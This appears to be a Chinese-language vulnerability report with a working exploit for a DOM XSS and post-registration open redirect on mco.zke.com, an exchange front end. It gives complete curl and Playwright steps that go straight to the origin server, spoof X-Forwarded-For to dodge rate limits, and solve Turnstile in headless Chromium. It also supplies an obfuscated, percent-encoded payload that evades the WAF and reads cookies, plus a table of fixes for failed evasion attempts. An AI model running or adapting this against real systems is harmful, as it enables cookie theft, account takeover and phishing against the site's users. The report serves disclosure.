# zke.com OTC 前端（mco.zke.com）注册确认 ?return= 未校验

## 一句话
`mco.zke.com` 注册页 `?return=` 参数在**邮箱注册确认成功之后**被 `unescape` 后直接赋给 `window.location.href`，
无协议/域名校验 → `javascript:` 在 mco 源内执行（DOM output encoding validation），
同时 `return=https://任意域` 构成注册后开放跳转。同业务的后端在 www 侧 chunk 里有 `/javascript:/` 过滤，mco 侧没有。

## 前置条件（缺一不成立）
1. 一个可读邮箱（一次性邮箱即可，例如自建/第三方 list 接口；读信接口常需重试）。
2. 能过注册 Turnstile：Xvfb + headful Chromium 在宿主页面内 `turnstile.render(sitekey)` 现场取**一次性** token（复用 → 错误码 106003）。
3. 注册 IP 频控用 `X-Forwarded-For` 伪造绕过（如 `104.28.44.19` 可过；`8.8.8.8` → 106012，`112.45.112.182` → 106105）。
4. 直连源站：`curl --resolve <host>:443:13.113.110.183` 并保留 Host（有系统代理/TUN 时 `--noproxy '*'`）。
5. 受害者侧：需在**带 payload 的注册页内**完成一次邮箱注册确认（JS 执行与跳转都发生在 confirm 成功后）。

## Step 1 · 静态判据（30 秒）
抓 mco 的注册路由 chunk（本例 `chunk-d5d82e0c.b52a0638.js`），全文件唯一一处 `unescape`：

```js
}).then((function(e){
  if("0"===e.code.toString())
    if(t.$bus.$emit("tip", ...),
       -1!==window.location.search.indexOf("return")){
      var i=window.location.search.substring(8);   // 直接切掉 "?return="
      window.location.href=unescape(i);            // ← sink：无协议/域名校验
    } else t.$router.push("/login");
```

判据：
- 存在 `location.href=unescape(` 且附近**没有** `/javascript:/i`、`startsWith('http')`、白名单域比较；
- 对照 www 侧同名 chunk 有 javascript: 过滤 → 只有 mco 这个入口能打。

## Step 2 · 发码（注册链路，XFF + Turnstile）
```bash
IP=13.113.110.183
R="--resolve www.zke.com:443:$IP --noproxy *"

# 2.1 建立注册上下文，拿一次性 token（cloudFlareToken 为 Xvfb 内 turnstile.render 现取的 ~730 字符）
curl -sS $R -X POST 'https://www.zke.com/fe-ex-api/encrypt/user/reg_email_chk_info' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 104.28.44.19' \
  --data '{"email":"<可读邮箱>","loginPword":"<b64(RSA_PKCS1v15(密码))>","newPassword":"<同上>",
           "invitedCode":"","geetest_challenge":"sys_conf_validate","geetest_seccode":"sys_conf_validate",
           "geetest_validate":"sys_conf_validate","verificationType":"3",
           "cloudFlareToken":"<turnstile 一次性 token>","uaTime":"YYYY-MM-DD HH:MM:SS"}'
# → {"code":0,"data":{"token":"<REG_TOKEN>"}}

# 2.2 触发发信
curl -sS $R -X POST 'https://www.zke.com/fe-ex-api/v4/common/emailValidCode' \
  -H 'Content-Type: application/json' \
  --data '{"token":"<REG_TOKEN>","operationType":"1","uaTime":"YYYY-MM-DD HH:MM:SS"}'
# → {"code":"0","msg":"success"}；邮箱收到「[ZKE] Mailbox registration」，6 位验证码
```

## Step 3 · 触发（Playwright，必须是 mco 源）
打开：
```
https://mco.zke.com/en_US/register?return=javascript%3A(...)
```
payload 整段 percent-encode（含 `{` `}` `(` `)` 不编码会被前置 AWS ELB/WAF 403；`alert(1)`/`function(` 也 403）。示例（读取 document.cookie 并落盘取证）：

```js
javascript:(()=>{
  var d=top['do'+'cument'], c=d['coo'+'kie'];
  d['bo'+'dy']['set'+'Attribute']('data-zzq','JSEXEC:'+c+'|'+location.origin);
  top['na'+'me']='JSEXEC:'+c;
})()
```

页面内驱动（Vue SPA，直接把控件的值塞进组件实例比填表更稳）：

```python
# 省略 import；page = browser.new_page()
page.goto("https://mco.zke.com/en_US/register?return=<percent-encoded>")
page.evaluate("""([token, code]) => {
  const el = document.querySelector('.page-register') || document.querySelector('#app');
  // 取 Vue 组件实例：先找到挂载了 page-register 的 DOM，再沿 __vue__/__vueParentComponent 上溯
  let v = el.__vue__;
  v.token = token;            // Step2 的 REG_TOKEN
  v.checkValue = code;        // 邮箱验证码
  v.dialogConfirm();          // 触发确认（内部 POST /fe-ex-api/user/reg_email_confirm）
}""", ["<REG_TOKEN>", "<EMAIL_CODE>"])
page.wait_for_timeout(5000)
print(page.url, page.evaluate("document.body.getAttribute('data-zzq')"), page.evaluate("window.name"))
```
确认请求：
```
POST https://mco.zke.com/fe-ex-api//user/reg_email_confirm?emailCode=<code>&token=<REG_TOKEN>
→ {"code":0,"msg":"success","data":{"uid":<uid>,"token":"<SESSION_TOKEN>"}}
```

## Step 4 · 判据（正向）
- `document.body[data-zzq] == "JSEXEC:lan=en_US; lan.sig=...|https://mco.zke.com"` → **JS 在 mco 源内执行且读到 document.cookie**（站点无 CSP，见同类 finding）。
- `window.name` 同步写入同样内容，可作为跨导航的二次取证。
- 开放跳转：第二次注册换 `?return=https://example.com/zke-open-redirect-canary`，确认成功后 `page.url` 已离开 mco（title = "Example Domain"）。
- 确认注册真实完成：用返回的会话令牌 `GET /fe-co-api/get_user_info?originUid=<uid>&companyId=<id>`（头 `exchange-token`）→ code 0；去掉令牌 → 10002。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 确认接口返回 code≠0 / 无 data.token | 邮箱验证码过期、REG_TOKEN 失效、未真正点确认 |
| WAF 403 | payload 未整体 percent-encode；含裸 `{}`、`alert(`、`function(` |
| 106003 | Turnstile token 被复用（必须每次 render 现取） |
| 106012 / 106105 | XFF 落在黑名单档，换如 104.28.44.19 一类 |
| 页面不执行 / 无 data-zzq | 打的是 www 入口（www chunk 过滤 javascript:）或 confirm 未成功 |
| 无 window.name | 该属性被后续导航覆盖，以 body data-zzq 为准 |

## 影响
- 注册确认页同源任意 JS：可读 `document.cookie` / `localStorage`，若受害者浏览器已有 mco 会话（token）则可外带导致账户接管。
- 同时是注册后开放跳转：可用于钓鱼/品牌滥用（确认成功后把用户送去任意外部域）。
- 触发依赖受害者在其标签页完成一次邮箱注册确认（社会工程/诱导注册场景），属需要前置条件的 DOM XSS，不是零交互反射。